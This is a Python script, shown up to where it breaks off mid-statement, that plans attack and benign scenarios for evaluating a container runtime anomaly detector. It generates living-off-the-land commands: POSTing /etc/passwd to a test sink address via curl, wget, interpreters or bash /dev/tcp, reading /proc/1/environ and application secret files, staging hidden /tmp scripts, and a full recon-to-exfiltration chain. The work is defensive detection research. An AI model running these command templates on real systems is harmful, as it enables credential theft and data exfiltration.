#!/usr/bin/env python3
"""Plan batch 14's per-image scenarios from each image's measured baseline.

Batch 14 repeats batch 12's design (plan_scenarios_batch12.py, itself batch 8's design in
docs/research/adversarial-scenarios.md made stronger) unchanged, on 30 new images. The
scenario kinds, commands and window mix are batch 12's, so the two batches compare directly:

  - living-off-the-land (LOTL) abnormals use ONLY binaries already in the image's
    measured baseline (or shell builtins). Batch 8 had four kinds (egress, recon,
    interpreter file read, bash /dev/tcp egress); batch 12 kept those four and added four:
      RT-AB-LOTL-CRED    credential harvesting: reads the main process's environment
                         (/proc/1/environ, where these recipes put database passwords)
                         and an application secret or config file, output discarded;
      RT-AB-LOTL-EXFIL   exfiltration: POSTs /etc/passwd to the outside address with a
                         baseline net tool or the bash /dev/tcp builtin;
      RT-AB-LOTL-STAGED  a script written with shell builtins only and run by the
                         baseline shell (sh /tmp/...), so no new executable appears;
      RT-AB-LOTL-CHAIN   a whole attack chain in ONE window: recon, credential read,
                         staging a copy in /tmp, exfiltration of the copy, clean-up,
                         spread across the window with the baseline's own sleep where
                         it has one.
    The 10 LOTL windows go round-robin over the kinds available on the image, newest
    kinds first, so every image gets the chain and the exfiltration twice where possible;
  - hard negatives (ground truth normal) are stronger in variety: up to three DIFFERENT
    benign tools absent from the baseline (batch 8 used one tool four times), one package
    listing with an absent package tool, and two NEW "LOTL look-alike" operator actions
    that use the same baseline tools as the attacks for a benign purpose (a request to the
    application's own port, reading /etc/os-release), so a detector that flags LOTL
    attacks can also be measured on benign use of the same tools;
  - the 8 normal windows and the 6 batch 1-7 abnormals kept for continuity are exactly
    batch 8's.

Every command avoids helper programs it does not declare: no pipes, no command
substitution, so each binary a window runs is in its cell's "binaries" and is checked
against the run's own baseline (scenarios.record_run_baseline_membership). The batch 8
lesson (an unmeasured "| head" in RT-AB-BUILTIN-EGRESS) is why: export.piped_helpers
would still catch a pipe, and check_scenarios_batch14.py compares the processes each
command really started (from Porygon's own exec events) with the declared binaries.
Nothing secret is printed: credential reads go to /dev/null and only the file name is
echoed; the exfiltrated file is /etc/passwd.

Inputs (read-only): the learning-only pass (measure_batch14.py) under
artifacts/runtime-batch14-baseline/raw/<key>/ (baseline.json, learning-events.json) and
the planner inventory of each image's check (check_batch14.py) under
artifacts/runtime-recipe-checks/batch14/<key>-check.json. Outputs: datasets/runtime/
batch14-tool-inventory.json (the inventory, copied so the dataset carries the evidence)
and datasets/runtime/batch14-scenario-plan.json. Nothing here runs a container.

    .venv/bin/python scripts/runtime/plan_scenarios_batch14.py            # write the plan
    .venv/bin/python scripts/runtime/plan_scenarios_batch14.py --summary  # coverage only
"""
from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parent))
from plan_scenarios_batch8 import ENTRYPOINT_HELPERS, interp_command  # noqa: E402
from recipes import BATCH14_ORDER, BATCH14_PLAN_FILE, BATCH14_RESERVES, RECIPES  # noqa: E402
from rt_common import RUNTIME_ROOT, read_json, utc_now  # noqa: E402
from scenarios import BATCH8_CONTINUITY, BATCH8_NORMAL  # noqa: E402

ROOT = RUNTIME_ROOT.parents[1]
MEASURE_RAW = ROOT / "artifacts" / "runtime-batch14-baseline" / "raw"
CHECKS = ROOT / "artifacts" / "runtime-recipe-checks" / "batch14"
INVENTORY_PATH = RUNTIME_ROOT / "batch14-tool-inventory.json"
PLAN_PATH = RUNTIME_ROOT / BATCH14_PLAN_FILE

EGRESS_HOST = "203.0.113.1"          # TEST-NET-3; batch 9's egress sink answers it on the run's network
EXFIL_URL = f"http://{EGRESS_HOST}/exfil"
STAGE_FILE = "/tmp/.cache-sess"      # attacker-shaped names, as RT-AB-DROPPED-SCRIPT's .sys-update.sh
SCRIPT_FILE = "/tmp/.cache-upd.sh"
CHAIN_GAP_SECONDS = 6
SHELLS = {"sh", "bash", "dash", "ash", "busybox"}

INTERPRETERS = ["node", "php", "python3", "python", "ruby", "perl"]
NET_TOOLS = ["curl", "wget", "node", "python3", "php", "perl"]
# Benign admin tools for novel-tool hard negatives, in preference order (batch 8's eight first).
# env is left out on purpose: it would print the recipes' throwaway passwords into the record.
NOVEL_COMMANDS = {
    "ps": "ps aux", "uname": "uname -a", "cat": "cat /etc/os-release", "ls": "ls -la /", "df": "df -h",
    "vmstat": "vmstat", "free": "free -m", "top": "top -bn1", "hostname": "hostname", "du": "du -sh /etc",
    "stat": "stat /etc/hostname", "nproc": "nproc", "uptime": "uptime", "lsblk": "lsblk", "mount": "mount",
    "whoami": "whoami", "date": "date -u",
}
NOVEL_TOOLS = list(NOVEL_COMMANDS)
PKG_COMMANDS = {"dpkg": "dpkg -l", "apk": "apk --no-network info", "rpm": "rpm -qa"}
# "dpkg -l" hands the listing to dpkg-query (measured by check_scenarios_batch12.py on nginx:1.21),
# so both are declared and both are checked against the run's baseline.
PKG_BINARIES = {"dpkg": ["dpkg", "dpkg-query"], "apk": ["apk"], "rpm": ["rpm"]}
# Credential and config files, most valuable first. /etc/shadow is left to RT-AB-READ-SHADOW
# (continuity) and directories are never planned.
SECRET_PRIORITY = [
    "/var/www/html/wp-config.php", "/opt/drupal/web/sites/default/settings.php",
    "/var/www/html/sites/default/settings.php", "/data/gitea/conf/app.ini", "/var/lib/gitea/custom/conf/app.ini",
    "/etc/gitea/app.ini", "/etc/grafana/grafana.ini", "/var/lib/grafana/grafana.db", "/opt/couchdb/etc/local.d/docker.ini",
    "/opt/couchdb/etc/local.ini", "/var/lib/rabbitmq/.erlang.cookie", "/etc/rabbitmq/rabbitmq.conf",
    "/opt/emqx/data/configs/cluster.hocon", "/opt/emqx/etc/emqx.conf", "/var/lib/postgresql/data/pg_hba.conf",
    "/home/postgres/pgdata/data/pg_hba.conf", "/etc/mysql/my.cnf", "/etc/my.cnf", "/juice-shop/config/default.yml",
    "/mosquitto/config/mosquitto.conf", "/etc/caddy/Caddyfile", "/var/solr/data/solr.xml",
    "/etc/kong/kong.conf.default", "/etc/nginx/nginx.conf", "/usr/local/apache2/conf/httpd.conf",
]

SCENARIOS = {
    "RT-AB-LOTL-CHAIN": ("attack chain (recon, credential read, staging, exfiltration, clean-up) with baseline "
                         "tools only", "abnormal", "abnormal", "lotl"),
    "RT-AB-LOTL-EXFIL": ("exfiltration of /etc/passwd by POST with a baseline net tool or bash /dev/tcp",
                         "abnormal", "abnormal", "lotl"),
    "RT-AB-LOTL-CRED": ("credential harvesting (process environment, application secrets) with baseline readers",
                        "abnormal", "abnormal", "lotl"),
    "RT-AB-LOTL-STAGED": ("script written with shell builtins and run by the baseline shell", "abnormal",
                          "abnormal", "lotl"),
    "RT-AB-LOTL-EGRESS": ("egress via a baseline-present net tool", "abnormal", "abnormal", "lotl"),
    "RT-AB-LOTL-INTERP": ("abnormal action inside a baseline-present interpreter", "abnormal", "abnormal", "lotl"),
    "RT-AB-BUILTIN-EGRESS": ("egress via a bash /dev/tcp builtin (no exec event)", "abnormal", "abnormal", "lotl"),
    "RT-AB-LOTL-RECON": ("recon via baseline-present helpers only", "abnormal", "abnormal", "lotl"),
    "RT-HN-NOVEL-TOOL": ("benign admin via a binary absent from the baseline", "hard_negative", "normal", "novel"),
    "RT-HN-NOVEL-PKG-QUERY": ("benign package listing via an absent package tool", "hard_negative", "normal", "novel"),
    "RT-HN-LOTL-LOOKALIKE": ("benign operator action with the same baseline tools the LOTL attacks use",
                             "hard_negative", "normal", "lookalike"),
}
LOTL_ORDER = ["RT-AB-LOTL-CHAIN", "RT-AB-LOTL-EXFIL", "RT-AB-LOTL-CRED", "RT-AB-LOTL-STAGED",
              "RT-AB-LOTL-EGRESS", "RT-AB-LOTL-INTERP", "RT-AB-BUILTIN-EGRESS", "RT-AB-LOTL-RECON"]
LOTL_SLOTS = 10
HN_SLOTS = 6
MIX = {"normal": "RT-NORMAL x7, RT-NORMAL-RESTART x1 (as batch 8)",
       "hard_negative": "RT-HN-NOVEL-TOOL x3 (different tools where the image has them), RT-HN-NOVEL-PKG-QUERY x1, "
                        "RT-HN-LOTL-LOOKALIKE x2 (local service check, config review); an unavailable one is "
                        "filled by another novel tool, then by a look-alike, and the fill is recorded",
       "lotl": f"{LOTL_SLOTS} windows round-robin over the image's available kinds in the order {LOTL_ORDER}",
       "continuity": f"{BATCH8_CONTINUITY} (as batch 8)",
       "totals": "14 normal-labelled (8 normal + 6 hard negative), 16 abnormal-labelled (10 LOTL + 6 continuity)"}


# ----------------------------------------------------------------------------- evidence
def baseline_palette(key: str) -> tuple[set[str], dict[str, float]]:
    """Binary basenames the measured baseline learned (process_name union executable basenames)."""
    baseline = read_json(MEASURE_RAW / key / "baseline.json", {}) or {}
    cd = (baseline.get("features") or {}).get("categorical_distributions") or {}
    names = set(cd.get("process_name") or {})
    exe_by_base: dict[str, float] = {}
    for path, share in (cd.get("executable") or {}).items():
        base = path.rsplit("/", 1)[-1]
        exe_by_base[base] = exe_by_base.get(base, 0.0) + float(share)
    return names | set(exe_by_base), exe_by_base


def health_binary(key: str) -> str | None:
    health = (RECIPES.get(key) or {}).get("health")
    if not isinstance(health, str) or not health.strip():
        return None
    return health.split()[0].rsplit("/", 1)[-1]


def health_probe_executables(key: str, hbin: str | None) -> set[str]:
    """The probe's own executables, read from the learning events (pg_isready runs as perl)."""
    probe = {hbin} if hbin else set()
    if hbin:
        for event in read_json(MEASURE_RAW / key / "learning-events.json", []) or []:
            if (event.get("process_name") or "") == hbin and event.get("executable"):
                probe.add(event["executable"].rsplit("/", 1)[-1])
    return probe


def provenance(binary: str, probe_execs: set[str]) -> str:
    if binary in probe_execs:
        return "health-probe"
    if binary in ENTRYPOINT_HELPERS:
        return "entrypoint"
    return "application"


def inventory_of(key: str) -> dict[str, Any] | None:
    report = read_json(CHECKS / f"{key}-check.json", {}) or {}
    return report.get("planner_inventory")


# ----------------------------------------------------------------------------- commands
def egress_get(tool: str) -> str:
    """A GET to the outside address with one baseline net tool (batch 8's commands, plus python3/php)."""
    if tool == "curl":
        return f"echo porygon-egress-via=curl; curl -sS -m 5 http://{EGRESS_HOST}/"
    if tool == "wget":
        return f"echo porygon-egress-via=wget; wget -q -T 5 -O- http://{EGRESS_HOST}/"
    if tool == "node":
        return ("echo porygon-egress-via=node; node -e "
                f"'require(\"http\").get({{host:\"{EGRESS_HOST}\",port:80,timeout:5000}},"
                "r=>r.pipe(process.stdout)).on(\"error\",e=>process.stdout.write(String(e.code||e)))'")
    if tool == "python3":
        return ("echo porygon-egress-via=python3; python3 -c "
                f"'import urllib.request as u;print(u.urlopen(\"http://{EGRESS_HOST}/\",timeout=5).read().decode())'")
    if tool == "php":
        return f"echo porygon-egress-via=php; php -r 'echo file_get_contents(\"http://{EGRESS_HOST}/\");'"
    if tool == "perl":
        return ("echo porygon-egress-via=perl; perl -MIO::Socket::INET -e "
                f"'my $s=IO::Socket::INET->new(PeerAddr=>\"{EGRESS_HOST}\",PeerPort=>80,"
                "Proto=>\"tcp\",Timeout=>5) or die \"connect failed: $!\\n\";"
                f" print $s \"GET / HTTP/1.0\\r\\nHost: {EGRESS_HOST}\\r\\n\\r\\n\"; print <$s>;'")
    raise ValueError(tool)


def exfil_post(tool: str, path: str) -> str:
    """POST the file at `path` to the outside address; the tool reads the file itself."""
    if tool == "curl":
        return f"curl -sS -m 5 --data-binary @{path} {EXFIL_URL}"
    if tool == "wget":
        return f"wget -q -T 5 -O- --post-file={path} {EXFIL_URL}"
    if tool == "node":
        return ("node -e 'const b=require(\"fs\").readFileSync(\"" + path + "\");"
                f"const r=require(\"http\").request({{host:\"{EGRESS_HOST}\",port:80,path:\"/exfil\",method:\"POST\","
                "timeout:5000,headers:{\"Content-Length\":b.length}},s=>s.pipe(process.stdout));"
                "r.on(\"error\",e=>process.stdout.write(String(e.code||e)));r.end(b)'")
    if tool == "python3":
        return ("python3 -c 'import urllib.request as u;"
                f"print(u.urlopen(u.Request(\"{EXFIL_URL}\",data=open(\"{path}\",\"rb\").read()),timeout=5)"
                ".read().decode())'")
    if tool == "php":
        return ("php -r '$c=stream_context_create([\"http\"=>[\"method\"=>\"POST\",\"timeout\"=>5,"
                f"\"content\"=>file_get_contents(\"{path}\")]]);echo file_get_contents(\"{EXFIL_URL}\",false,$c);'")
    if tool == "perl":
        return ("perl -MIO::Socket::INET -e 'open(F,\"<\",\"" + path + "\") or die; local $/; my $b=<F>;"
                f" my $s=IO::Socket::INET->new(PeerAddr=>\"{EGRESS_HOST}\",PeerPort=>80,Proto=>\"tcp\",Timeout=>5)"
                " or die \"connect failed: $!\\n\"; print $s \"POST /exfil HTTP/1.0\\r\\nHost: "
                f"{EGRESS_HOST}\\r\\nContent-Length: \".length($b).\"\\r\\n\\r\\n$b\"; print <$s>;'")
    if tool == "bash-devtcp":
        # The body is read with the read builtin and sent through bash's /dev/tcp: no exec but bash.
        return ("bash -c 'b=; while IFS= read -r l; do b=\"$b$l\"$'\"'\"'\\n'\"'\"'; done < " + path + "; "
                f"exec 3<>/dev/tcp/{EGRESS_HOST}/80 && printf \"POST /exfil HTTP/1.0\\r\\nHost: {EGRESS_HOST}\\r\\n"
                "Content-Length: %s\\r\\n\\r\\n%s\" \"${#b}\" \"$b\" >&3 && IFS= read -r r <&3 && echo \"$r\"' 2>&1 || true")
    raise ValueError(tool)


def devtcp_get() -> str:
    """batch 8's bash /dev/tcp egress without the "| head -n 1" helper: the reply's first line is
    read with the read builtin, so bash is the only binary the window runs."""
    return ("echo porygon-egress-via=bash-devtcp; "
            f"bash -c 'exec 3<>/dev/tcp/{EGRESS_HOST}/80 && printf \"GET / HTTP/1.0\\r\\nHost: {EGRESS_HOST}\\r\\n\\r\\n\" >&3 "
            "&& IFS= read -r line <&3 && echo \"$line\"' 2>&1 || true")


def target_kind(path: str) -> str:
    """What a credential-read target holds, for analysis (no content is ever read into the record)."""
    if path == "/proc/1/environ":
        return "process-environment"
    if path in ("/etc/nginx/nginx.conf", "/usr/local/apache2/conf/httpd.conf", "/etc/kong/kong.conf.default",
                "/etc/caddy/Caddyfile", "/var/solr/data/solr.xml", "/mosquitto/config/mosquitto.conf"):
        return "service-config"
    return "application-secret-or-config"


def read_discard(path: str, reader: str | None) -> str:
    """Read `path` without printing it; echo only that it was read."""
    if reader == "cat":
        body = f"cat {path} >/dev/null"
    elif reader == "head":
        body = f"head -c 65536 {path} >/dev/null"
    else:
        # The read builtin returns 1 at end of file without a newline (/proc/1/environ has none),
        # so success is "the redirect opened and read something", not read's exit status.
        body = f"x=; read -r x < {path} || [ -n \"$x\" ]"
    return f"{body} && echo porygon-cred-read={path} || echo porygon-cred-denied={path}"


# ----------------------------------------------------------------------------- planning
class Image:
    def __init__(self, key: str, inv: dict[str, Any]):
        self.key, self.inv = key, inv
        self.shipped = set(inv.get("present") or [])
        self.resolves = {t: v["real"] for t, v in (inv.get("tools") or {}).items() if v}
        self.palette, _ = baseline_palette(key)
        self.hbin = health_binary(key)
        self.probe_execs = health_probe_executables(key, self.hbin)
        if not inv.get("perl_io_socket_inet"):
            self.net_shipped = self.shipped - {"perl"}
        else:
            self.net_shipped = set(self.shipped)
        devtcp = inv.get("bash_devtcp") or {}
        self.devtcp = ("bash" in self.palette and "bash" in self.shipped and devtcp.get("returncode") == 0
                       and devtcp.get("sink_logged", 0) > 0)
        self.tmp = bool(inv.get("tmp_writable"))

    def present(self, tool: str, net: bool = False) -> bool:
        return tool in self.palette and tool in (self.net_shipped if net else self.shipped)

    def first_present(self, tools: list[str], net: bool = False) -> str | None:
        return next((t for t in tools if self.present(t, net)), None)

    def absent(self, tools: list[str]) -> list[str]:
        return [t for t in tools if t not in self.palette and t in self.shipped]

    def prov(self, binaries: list[str]) -> list[str]:
        return [provenance(b, self.probe_execs) for b in binaries]

    def reader(self) -> str | None:
        return self.first_present(["cat", "head"])

    def cred_targets(self) -> list[str]:
        readable = set(self.inv.get("readable_files") or [])
        out = ["/proc/1/environ"] if "/proc/1/environ" in readable else []
        app = next((f for f in SECRET_PRIORITY if f in readable), None)
        return out + ([app] if app else [])


def cell(sid: str, binaries: list[str], command: str, probe: list[str], img: Image, **extra: Any) -> dict[str, Any]:
    binaries = list(dict.fromkeys(binaries))
    out = {"scenario_id": sid, "available": True, "binaries": binaries, "provenance": img.prov(binaries),
           "builtin_only": not binaries, "command": command, "falco_probe": probe}
    if len(binaries) == 1:
        out["binary"] = binaries[0]
        out["resolves_to"] = img.resolves.get(binaries[0])
    out.update(extra)
    return out


def unavailable(sid: str, reason: str) -> dict[str, Any]:
    return {"scenario_id": sid, "available": False, "reason": reason}


def lotl_cells(img: Image) -> dict[str, dict[str, Any]]:
    c: dict[str, dict[str, Any]] = {}
    net = img.first_present(NET_TOOLS, net=True)
    exfil_tool = net or ("bash-devtcp" if img.devtcp else None)
    reader = img.reader()
    targets = img.cred_targets()

    # RT-AB-LOTL-EGRESS / -INTERP / -RECON / RT-AB-BUILTIN-EGRESS: batch 8's four kinds.
    c["RT-AB-LOTL-EGRESS"] = (cell("RT-AB-LOTL-EGRESS", [net], egress_get(net), [EGRESS_HOST], img) if net else
                              unavailable("RT-AB-LOTL-EGRESS", "no net tool both in the baseline and shipped"))
    interp = img.first_present(INTERPRETERS)
    c["RT-AB-LOTL-INTERP"] = (cell("RT-AB-LOTL-INTERP", [interp], interp_command(interp), ["/etc/passwd"], img)
                              if interp else unavailable("RT-AB-LOTL-INTERP", "no interpreter in the baseline"))
    used, parts = [], ["echo porygon-recon-via=lotl"]
    if img.present("id"):
        parts.append("id"); used.append("id")
    if img.present("cat"):
        parts.append("cat /etc/passwd"); used.append("cat")
    elif img.present("head"):
        parts.append("head -n 50 /etc/passwd"); used.append("head")
    else:
        parts.append('while IFS= read -r line; do echo "$line"; done < /etc/passwd')
    if img.present("find"):
        parts.append("find / -maxdepth 2 -name '*.conf' 2>/dev/null || true"); used.append("find")
    c["RT-AB-LOTL-RECON"] = cell("RT-AB-LOTL-RECON", used, "; ".join(parts), ["/etc/passwd"], img)
    c["RT-AB-BUILTIN-EGRESS"] = (cell("RT-AB-BUILTIN-EGRESS", ["bash"], devtcp_get(), [EGRESS_HOST], img,
                                      note="no new exec; egress is a shell builtin")
                                 if img.devtcp else unavailable("RT-AB-BUILTIN-EGRESS",
                                                                "no bash in the baseline, or /dev/tcp did not reach the sink"))

    # RT-AB-LOTL-CRED: process environment plus one application secret, never printed.
    if targets:
        cmd = "echo porygon-cred-via=" + (reader or "read-builtin") + "; " + "; ".join(
            read_discard(t, reader) for t in targets)
        c["RT-AB-LOTL-CRED"] = cell("RT-AB-LOTL-CRED", [reader] if reader else [], cmd, targets, img,
                                    targets=targets, target_kinds=[target_kind(t) for t in targets])
    else:
        c["RT-AB-LOTL-CRED"] = unavailable("RT-AB-LOTL-CRED", "no candidate secret file is readable by the exec user")

    # RT-AB-LOTL-EXFIL: POST /etc/passwd out.
    if exfil_tool:
        bins = ["bash"] if exfil_tool == "bash-devtcp" else [exfil_tool]
        c["RT-AB-LOTL-EXFIL"] = cell("RT-AB-LOTL-EXFIL", bins,
                                     f"echo porygon-exfil-via={exfil_tool}; {exfil_post(exfil_tool, '/etc/passwd')}",
                                     [EGRESS_HOST], img, variant=exfil_tool)
    else:
        c["RT-AB-LOTL-EXFIL"] = unavailable("RT-AB-LOTL-EXFIL", "no baseline net tool and no usable bash /dev/tcp")

    # RT-AB-LOTL-STAGED: a script written by printf (a builtin) and run by the baseline shell.
    if img.tmp and img.present("sh"):
        lines = ["echo porygon-staged=start", 'while IFS= read -r l; do :; done < /etc/passwd']
        bins = ["sh"]
        if net:
            lines.append(egress_get(net).split("; ", 1)[1]); bins.append(net)
        elif img.devtcp:
            lines.append(devtcp_get().split("; ", 1)[1]); bins.append("bash")
        cleanup, cbin = (f"rm -f {SCRIPT_FILE}", ["rm"]) if img.present("rm") else (f": > {SCRIPT_FILE}", [])
        # printf '%s\n' writes each line verbatim (no format escapes in the lines themselves).
        args = " ".join("'" + line.replace("'", "'\"'\"'") + "'" for line in lines)
        cmd = (f"echo porygon-staged-via=sh; printf '%s\\n' {args} > {SCRIPT_FILE}; sh {SCRIPT_FILE}; {cleanup}")
        c["RT-AB-LOTL-STAGED"] = cell("RT-AB-LOTL-STAGED", bins + cbin, cmd, [SCRIPT_FILE], img,
                                      steps=["write script with printf", "sh script"] + (["egress"] if len(bins) > 1
                                                                                         else []) + ["clean-up"])
    else:
        c["RT-AB-LOTL-STAGED"] = unavailable("RT-AB-LOTL-STAGED", "/tmp not writable or sh not in the baseline")

    # RT-AB-LOTL-CHAIN: recon -> credential read -> staging -> exfiltration -> clean-up.
    if img.tmp and exfil_tool:
        gap = img.present("sleep")
        bins: list[str] = []
        steps: list[tuple[str, str]] = []
        if img.present("id"):
            steps.append(("recon", "id")); bins.append("id")
        else:
            steps.append(("recon", 'while IFS= read -r l; do :; done < /etc/passwd'))
        if targets:
            steps.append(("credential", read_discard(targets[0], reader)))
            bins += [reader] if reader else []
        if img.present("cat"):
            steps.append(("stage", f"cat /etc/passwd > {STAGE_FILE}")); bins.append("cat")
        else:
            steps.append(("stage", f"while IFS= read -r l; do echo \"$l\"; done < /etc/passwd > {STAGE_FILE}"))
        steps.append(("exfiltrate", exfil_post(exfil_tool, STAGE_FILE)))
        bins += ["bash"] if exfil_tool == "bash-devtcp" else [exfil_tool]
        if img.present("rm"):
            steps.append(("clean-up", f"rm -f {STAGE_FILE}")); bins.append("rm")
        else:
            steps.append(("clean-up", f": > {STAGE_FILE}"))
        parts = []
        for i, (name, step) in enumerate(steps):
            if i and gap:
                parts.append(f"sleep {CHAIN_GAP_SECONDS}")
            parts.append(f"echo porygon-chain-step={name}; {step}")
        if gap:
            bins.append("sleep")
        c["RT-AB-LOTL-CHAIN"] = cell("RT-AB-LOTL-CHAIN", bins, "; ".join(parts),
                                     [EGRESS_HOST, STAGE_FILE] + targets[:1], img,
                                     steps=[n for n, _ in steps], variant=exfil_tool,
                                     targets=targets[:1])
    else:
        c["RT-AB-LOTL-CHAIN"] = unavailable("RT-AB-LOTL-CHAIN", "/tmp not writable or no way to exfiltrate")
    return c


def hn_cells(img: Image) -> tuple[dict[str, dict[str, Any]], list[str]]:
    """Hard-negative cells, and the six cell names in slot order."""
    c: dict[str, dict[str, Any]] = {}
    novel = img.absent(NOVEL_TOOLS)
    for tool in novel:
        c[f"RT-HN-NOVEL-TOOL:{tool}"] = cell("RT-HN-NOVEL-TOOL", [tool],
                                             f"echo porygon-novel-via={tool}; {NOVEL_COMMANDS[tool]}", [tool], img,
                                             variant=tool)
    pkg = next((t for t in img.absent(list(PKG_COMMANDS)) if not set(PKG_BINARIES[t]) & img.palette), None)
    if pkg:
        c["RT-HN-NOVEL-PKG-QUERY"] = cell("RT-HN-NOVEL-PKG-QUERY", PKG_BINARIES[pkg],
                                          f"echo porygon-novel-via={pkg}; {PKG_COMMANDS[pkg]}", [pkg], img, variant=pkg)
    # Look-alike 1: the application's own port, with the tool an egress attack would use.
    recipe = RECIPES[img.key]
    port = recipe.get("port")
    web = recipe.get("driver") == "http"
    local = img.first_present(["curl", "wget"], net=True) if web else None
    if local == "curl":
        c["RT-HN-LOTL-LOOKALIKE:local-service"] = cell(
            "RT-HN-LOTL-LOOKALIKE", ["curl"], "echo porygon-lookalike=local-service; "
            f"curl -sS -m 5 -o /dev/null -w 'porygon-local-status=%{{http_code}}\\n' http://127.0.0.1:{port}/",
            [f"127.0.0.1:{port}"], img, variant="local-service")
    elif local == "wget":
        c["RT-HN-LOTL-LOOKALIKE:local-service"] = cell(
            "RT-HN-LOTL-LOOKALIKE", ["wget"], "echo porygon-lookalike=local-service; "
            f"wget -q -T 5 -O /dev/null http://127.0.0.1:{port}/ && echo porygon-local-status=ok",
            [f"127.0.0.1:{port}"], img, variant="local-service")
    elif img.devtcp and port:
        c["RT-HN-LOTL-LOOKALIKE:local-service"] = cell(
            "RT-HN-LOTL-LOOKALIKE", ["bash"], "echo porygon-lookalike=local-service; "
            f"bash -c 'exec 3<>/dev/tcp/127.0.0.1/{port} && echo porygon-local-port-open' 2>&1 || true",
            [f"127.0.0.1/{port}"], img, variant="local-service")
    # Look-alike 2: read a harmless file with the reader the credential attack uses.
    reader = img.reader()
    if reader == "cat":
        cmd, bins = "cat /etc/os-release", ["cat"]
    elif reader == "head":
        cmd, bins = "head -n 20 /etc/os-release", ["head"]
    else:
        cmd, bins = 'while IFS= read -r line; do echo "$line"; done < /etc/os-release', []
    c["RT-HN-LOTL-LOOKALIKE:config-review"] = cell("RT-HN-LOTL-LOOKALIKE", bins,
                                                    f"echo porygon-lookalike=config-review; {cmd}", ["/etc/os-release"],
                                                    img, variant="config-review")

    wanted = ([f"RT-HN-NOVEL-TOOL:{t}" for t in novel[:3]] + [None] * (3 - min(3, len(novel)))
              + ["RT-HN-NOVEL-PKG-QUERY" if pkg else None]
              + ["RT-HN-LOTL-LOOKALIKE:local-service" if "RT-HN-LOTL-LOOKALIKE:local-service" in c else None,
                 "RT-HN-LOTL-LOOKALIKE:config-review"])
    spare = [f"RT-HN-NOVEL-TOOL:{t}" for t in novel[3:]]
    fallback = ([f"RT-HN-NOVEL-TOOL:{t}" for t in novel[:3]]
                + [k for k in ("RT-HN-LOTL-LOOKALIKE:local-service", "RT-HN-LOTL-LOOKALIKE:config-review") if k in c])
    slots, used = [], 0
    for name in wanted:
        if name is None:
            if spare:
                name = spare.pop(0)
            else:
                name = fallback[used % len(fallback)]
                used += 1
        slots.append(name)
    assert len(slots) == HN_SLOTS
    # Only the cells a window uses go into the plan. A novel tool is absent from the baseline,
    # so "why it is in the baseline" (provenance) does not apply to it.
    kept = {name: c[name] for name in dict.fromkeys(slots)}
    for name, entry in kept.items():
        if entry["scenario_id"] != "RT-HN-LOTL-LOOKALIKE":
            entry.pop("provenance", None)
    return kept, slots


def plan_image(key: str) -> dict[str, Any]:
    recipe = RECIPES.get(key)
    inv = inventory_of(key)
    if recipe is None:
        return {"error": "no recipe"}
    if not inv or not inv.get("present"):
        return {"error": "no planner inventory (run check_batch14.py)"}
    if not (MEASURE_RAW / key / "baseline.json").is_file():
        return {"error": "no measured baseline (run measure_batch14.py)"}
    img = Image(key, inv)
    if not img.palette:
        return {"error": "measured baseline is empty"}
    scen = lotl_cells(img)
    hn, hn_slots = hn_cells(img)
    scen.update(hn)
    lotl = [sid for sid in LOTL_ORDER if scen[sid].get("available")]
    if not lotl:
        return {"error": "no LOTL scenario is available"}
    slots = ([{"scenario_id": sid, "cell": None} for sid, *_ in BATCH8_NORMAL]
             + [{"scenario_id": scen[name]["scenario_id"], "cell": name} for name in hn_slots]
             + [{"scenario_id": lotl[i % len(lotl)], "cell": lotl[i % len(lotl)]} for i in range(LOTL_SLOTS)]
             + [{"scenario_id": sid, "cell": None} for sid in BATCH8_CONTINUITY])
    assert len(slots) == 30
    return {"tag": recipe["tag"], "driver": recipe.get("driver"), "health_binary": img.hbin,
            "palette": sorted(img.palette), "measured_baseline": {
                "file": str((MEASURE_RAW / key / "baseline.json").relative_to(ROOT))
                if (MEASURE_RAW / key).is_relative_to(ROOT) else str(MEASURE_RAW / key / "baseline.json"),
                "baseline_id": (read_json(MEASURE_RAW / key / "status.json", {}) or {}).get("baseline_id"),
                "training_start": (read_json(MEASURE_RAW / key / "status.json", {}) or {}).get("training_start"),
                "training_end": (read_json(MEASURE_RAW / key / "status.json", {}) or {}).get("training_end")},
            "lotl_available": lotl, "hn_slots": hn_slots, "scenarios": scen, "slots": slots}


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("keys", nargs="*", help="keys to plan (default: every batch 14 primary and reserve)")
    parser.add_argument("--summary", action="store_true", help="print coverage only; write nothing")
    parser.add_argument("--measure-raw", help=argparse.SUPPRESS)  # tests only: another baseline folder
    parser.add_argument("--out", help=argparse.SUPPRESS)          # tests only: write the plan elsewhere
    args = parser.parse_args()
    global MEASURE_RAW, PLAN_PATH, INVENTORY_PATH
    if args.measure_raw:
        MEASURE_RAW = Path(args.measure_raw).resolve()
    if args.out:
        PLAN_PATH = Path(args.out).resolve()
        INVENTORY_PATH = PLAN_PATH.with_name(PLAN_PATH.stem + "-inventory.json")
    keys = args.keys or (BATCH14_ORDER + BATCH14_RESERVES)
    per_image = {key: plan_image(key) for key in keys}
    missing = {k: v["error"] for k, v in per_image.items() if "error" in v}
    planned = {k: v for k, v in per_image.items() if "error" not in v}
    coverage: dict[str, int] = {sid: 0 for sid in SCENARIOS}
    windows: dict[str, int] = {sid: 0 for sid in SCENARIOS}
    for info in planned.values():
        for sid in {c["scenario_id"] for c in info["scenarios"].values() if c.get("available")}:
            coverage[sid] += 1
        for slot in info["slots"]:
            if slot["scenario_id"] in windows:
                windows[slot["scenario_id"]] += 1
    primaries = [k for k in BATCH14_ORDER if k in planned]
    print(f"planned {len(planned)} image(s) ({len(primaries)}/{len(BATCH14_ORDER)} primaries); "
          f"{len(missing)} without evidence yet")
    for k, why in missing.items():
        print(f"  MISSING {k}: {why}")
    print("\nimages where each scenario is available, and planned windows:")
    for sid in SCENARIOS:
        print(f"  {sid:24s} {coverage[sid]:2d}/{len(planned)} images  {windows[sid]:3d} windows")
    if args.summary:
        return 0
    def rel(path: Path) -> str:
        return str(path.relative_to(ROOT)) if path.is_relative_to(ROOT) else str(path)

    inventory = {"generated_at": utc_now(), "source": str(CHECKS.relative_to(ROOT)),
                 "images": {k: inventory_of(k) for k in keys if inventory_of(k)}}
    INVENTORY_PATH.write_text(json.dumps(inventory, indent=1, sort_keys=True) + "\n", encoding="utf-8")
    plan = {"batch": "batch14", "generated_at": utc_now(), "panel": BATCH14_ORDER, "reserves": BATCH14_RESERVES,
            "measured_baselines": rel(MEASURE_RAW), "inventory": INVENTORY_PATH.name,
